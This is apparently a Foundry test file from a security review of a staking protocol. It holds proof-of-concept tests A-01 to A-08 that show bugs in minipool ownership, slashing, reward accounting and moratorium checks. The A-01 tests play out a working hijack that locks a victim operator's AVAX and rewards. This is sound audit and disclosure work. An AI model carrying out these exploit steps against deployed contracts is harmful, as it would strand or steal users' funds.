// SPDX-License-Identifier: GPL-3.0-only
pragma solidity 0.8.17;

import "../unit/utils/BaseTest.sol";

/// Reviewer A (value flows) proofs. Each test PASSES while the bug exists.
contract ReviewATest is BaseTest {
	using FixedPointMathLib for uint256;

	address internal victim;
	address internal attacker;

	function setUp() public override {
		super.setUp();
		victim = getActorWithTokens("victim", 3000 ether, 5000 ether);
		attacker = getActorWithTokens("attacker", 3000 ether, 5000 ether);
		vm.deal(address(this), 100_000 ether);
	}

	function _stake(address who, uint256 amt) internal {
		vm.startPrank(who);
		ggp.approve(address(staking), amt);
		staking.stakeGGP(amt);
		vm.stopPrank();
	}

	// A-01: anyone can re-create (hijack) another operator's minipool while it is Withdrawable;
	// the original owner can no longer withdraw his AVAX + rewards.
	function test_A01_hijackWithdrawableMinipoolLocksOwnerFunds() public {
		_stake(victim, 200 ether);
		vm.startPrank(victim);
		MinipoolManager.Minipool memory mp = createAndStartMinipool(1000 ether, 1000 ether, 14 days);
		vm.stopPrank();

		skip(14 days);
		rialto.processMinipoolEndWithRewards(mp.nodeID);
		mp = minipoolMgr.getMinipoolByNodeID(mp.nodeID);
		assertEq(mp.status, uint256(MinipoolStatus.Withdrawable));
		uint256 victimDue = mp.avaxNodeOpAmt + mp.avaxNodeOpRewardAmt;
		assertGt(victimDue, 1000 ether);

		// attacker (any user with GGP staked) overwrites the record
		_stake(attacker, 200 ether);
		uint256 attackerBalBefore = attacker.balance;
		vm.prank(attacker);
		minipoolMgr.createMinipool{value: 1000 ether}(mp.nodeID, 14 days, 0.02 ether, 1000 ether);
		assertEq(minipoolMgr.getMinipoolByNodeID(mp.nodeID).owner, attacker);

		// victim locked out
		vm.prank(victim);
		vm.expectRevert(MinipoolManager.OnlyOwner.selector);
		minipoolMgr.withdrawMinipoolFunds(mp.nodeID);

		// attacker cancels and recovers his own deposit at no cost
		skip(5 seconds);
		vm.prank(attacker);
		minipoolMgr.cancelMinipool(mp.nodeID);
		assertEq(attacker.balance, attackerBalBefore);

		// victim's AVAX + rewards are stranded in the vault with no record pointing at them
		assertEq(vault.balanceOf("MinipoolManager"), victimDue);
		assertEq(staking.getAVAXStake(victim), 1000 ether);
		vm.prank(victim);
		vm.expectRevert(MinipoolManager.OnlyOwner.selector);
		minipoolMgr.withdrawMinipoolFunds(mp.nodeID);
	}

	// A-01 variant: the same hijack works in the Error state.
	function test_A01b_hijackErrorMinipoolLocksOwnerFunds() public {
		_stake(victim, 200 ether);
		address nodeID = address(0xBEEF01);
		vm.prank(victim);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);
		rialto.depositggAVAX(2000 ether);
		vm.prank(address(rialto));
		minipoolMgr.claimAndInitiateStaking(nodeID);
		vm.prank(address(rialto));
		minipoolMgr.recordStakingError{value: 2000 ether}(nodeID, bytes32("err"));

		_stake(attacker, 200 ether);
		vm.prank(attacker);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);

		vm.prank(victim);
		vm.expectRevert(MinipoolManager.OnlyOwner.selector);
		minipoolMgr.withdrawMinipoolFunds(nodeID);
		assertEq(vault.balanceOf("MinipoolManager"), 2000 ether); // 1000 victim (stranded) + 1000 attacker
	}

	// A-02: slash amount is not capped at the operator's GGP stake. With minimum collateral (10%) and a
	// duration > 365 days, recordStakingEnd for a failed validation reverts (underflow), so the failure
	// can never be recorded with a slash; the only exit (recordStakingError) returns everything unslashed.
	function test_A02_slashAboveStakeRevertsRecordStakingEnd() public {
		_stake(victim, 100 ether); // 10% of 1000 AVAX assigned at price 1
		vm.startPrank(victim);
		MinipoolManager.Minipool memory mp = createAndStartMinipool(1000 ether, 1000 ether, 400 days);
		vm.stopPrank();

		skip(14 days);
		vm.expectRevert(); // arithmetic underflow in Storage.subUint via Staking.slashGGP
		rialto.processMinipoolEndWithoutRewards(mp.nodeID);

		// Only remaining exit for Rialto: recordStakingError -> no slash at all
		vm.prank(address(rialto));
		minipoolMgr.recordStakingError{value: 2000 ether}(mp.nodeID, bytes32("noRewards"));
		uint256 balBefore = victim.balance;
		vm.startPrank(victim);
		minipoolMgr.withdrawMinipoolFunds(mp.nodeID);
		staking.withdrawGGP(100 ether);
		vm.stopPrank();
		assertEq(victim.balance - balBefore, 1000 ether);
		assertEq(staking.getGGPStake(victim), 0);
	}

	// A-03: slash uses the full requested duration, not the validation period that actually failed.
	function test_A03_slashUsesFullDurationNotStakedPeriod() public {
		_stake(victim, 1000 ether);
		vm.startPrank(victim);
		MinipoolManager.Minipool memory mp = createAndStartMinipool(1000 ether, 1000 ether, 365 days);
		vm.stopPrank();

		skip(14 days);
		rialto.processMinipoolEndWithoutRewards(mp.nodeID);
		mp = minipoolMgr.getMinipoolByNodeID(mp.nodeID);
		uint256 stakedPeriod = mp.endTime - mp.startTime;
		assertEq(stakedPeriod, 14 days);
		uint256 proRata = minipoolMgr.calculateGGPSlashAmt(minipoolMgr.getExpectedAVAXRewardsAmt(stakedPeriod, 1000 ether));
		assertEq(mp.ggpSlashAmt, 100 ether); // one full year of expected rewards
		assertGt(mp.ggpSlashAmt, proRata * 25); // ~26x the pro-rata slash for 14 days
		assertEq(staking.getGGPStake(victim), 900 ether);
	}

	// A-04: AVAX-assigned high-water mark is double counted after recreateMinipool, inflating GGP reward weight.
	function test_A04_highWaterDoubleCountedOnRecreate() public {
		_stake(victim, 4000 ether);
		vm.startPrank(victim);
		MinipoolManager.Minipool memory mp = createAndStartMinipool(1000 ether, 1000 ether, 14 days);
		vm.stopPrank();
		assertEq(staking.getAVAXAssignedHighWater(victim), 1000 ether);

		skip(14 days);
		rialto.processMinipoolEndWithRewards(mp.nodeID);
		vm.prank(address(rialto));
		minipoolMgr.recreateMinipool(mp.nodeID);
		rialto.depositggAVAX(20_000 ether);
		rialto.processMinipoolStart(mp.nodeID);

		uint256 assigned = staking.getAVAXAssigned(victim);
		uint256 hw = staking.getAVAXAssignedHighWater(victim);
		assertGt(assigned, 1000 ether);
		// the true max ever assigned is `assigned`; the stored high water is 1000 + assigned
		assertEq(hw, 1000 ether + assigned);
		// effective GGP (price 1) exceeds the 150% cap on what was ever really assigned
		assertGt(staking.getEffectiveGGPStaked(victim), assigned.mulWadDown(1.5 ether) + 1000 ether);
	}

	// A-05: recordStakingError never decrements the staker's minipool count.
	function test_A05_errorPathLeavesMinipoolCount() public {
		_stake(victim, 200 ether);
		address nodeID = address(0xBEEF02);
		vm.prank(victim);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);
		rialto.depositggAVAX(2000 ether);
		vm.prank(address(rialto));
		minipoolMgr.claimAndInitiateStaking(nodeID);
		vm.prank(address(rialto));
		minipoolMgr.recordStakingError{value: 2000 ether}(nodeID, bytes32("err"));
		vm.prank(victim);
		minipoolMgr.withdrawMinipoolFunds(nodeID);

		assertEq(minipoolMgr.getMinipoolByNodeID(nodeID).status, uint256(MinipoolStatus.Finished));
		assertEq(staking.getAVAXAssigned(victim), 0);
		assertEq(staking.getAVAXStake(victim), 0);
		assertEq(staking.getMinipoolCount(victim), 1); // should be 0
		uint256 start0 = staking.getRewardsStartTime(victim);
		assertGt(start0, 0);

		// a rewards cycle runs; with count 0 the distribution would reset rewardsStartTime to 0
		vm.startPrank(guardian);
		ggp.approve(address(vault), 1_000_000 ether);
		vault.depositToken("RewardsPool", ggp, 1_000_000 ether);
		vm.stopPrank();
		skip(29 days);
		rewardsPool.startRewardsCycle();
		vm.prank(address(rialto));
		nopClaim.calculateAndDistributeRewards(victim, 1 ether);
		assertEq(staking.getRewardsStartTime(victim), start0); // not reset

		// consequence: a brand-new minipool is instantly eligible for GGP rewards (14 day minimum skipped)
		vm.prank(victim);
		minipoolMgr.createMinipool{value: 1000 ether}(address(0xBEEF03), 14 days, 0.02 ether, 1000 ether);
		assertTrue(nopClaim.isEligible(victim));
	}

	// A-06: cancel moratorium is measured from the owner's rewardsStartTime, not the minipool's creation.
	function test_A06_cancelMoratoriumBypass() public {
		store.setUint(keccak256("ProtocolDAO.MinipoolCancelMoratoriumSeconds"), 5 days);
		_stake(victim, 400 ether);
		vm.startPrank(victim);
		minipoolMgr.createMinipool{value: 1000 ether}(address(0xA1), 14 days, 0.02 ether, 1000 ether);
		skip(6 days);
		minipoolMgr.createMinipool{value: 1000 ether}(address(0xA2), 14 days, 0.02 ether, 1000 ether);
		// created this very block, cancel succeeds despite 5 day moratorium
		minipoolMgr.cancelMinipool(address(0xA2));
		vm.stopPrank();
		assertEq(minipoolMgr.getMinipoolByNodeID(address(0xA2)).status, uint256(MinipoolStatus.Canceled));
	}

	// A-07: inflation for the partial interval at each cycle start is dropped forever.
	function test_A07_inflationRemainderLost() public {
		vm.startPrank(guardian);
		ggp.approve(address(vault), 1_000_000 ether);
		vault.depositToken("RewardsPool", ggp, 1_000_000 ether);
		vm.stopPrank();
		uint256 t0 = rewardsPool.getInflationIntervalStartTime();

		skip(28 days + 23 hours);
		rewardsPool.startRewardsCycle();
		skip(28 days + 23 hours);
		rewardsPool.startRewardsCycle();

		uint256 elapsedIntervals = (block.timestamp - t0) / 1 days; // 57
		assertEq(elapsedIntervals, 57);
		uint256 expected = 18_000_000 ether;
		uint256 rate = dao.getInflationIntervalRate();
		for (uint256 i = 0; i < elapsedIntervals; i++) expected = expected.mulWadDown(rate);
		uint256 minted56 = 18_000_000 ether;
		for (uint256 i = 0; i < 56; i++) minted56 = minted56.mulWadDown(rate);
		assertEq(dao.getTotalGGPCirculatingSupply(), minted56);
		assertLt(dao.getTotalGGPCirculatingSupply(), expected);
		assertEq(rewardsPool.getInflationIntervalStartTime(), block.timestamp); // remainder dropped
	}

	// A-08 (K07): MinipoolManager.receiveWithdrawalAVAX accepts AVAX from anyone, sibling TokenggAVAX.receive does not.
	function test_A08_receiveWithdrawalAVAXNoCallerCheck() public {
		address outsider = getActor("outsider");
		vm.deal(outsider, 1 ether);
		vm.prank(outsider);
		minipoolMgr.receiveWithdrawalAVAX{value: 1 ether}();
		assertEq(address(minipoolMgr).balance, 1 ether); // stuck: no path ever spends contract balance outside vault flows

		vm.deal(outsider, 1 ether);
		vm.prank(outsider);
		(bool ok, ) = address(ggAVAX).call{value: 1 ether}("");
		assertFalse(ok);
	}
}
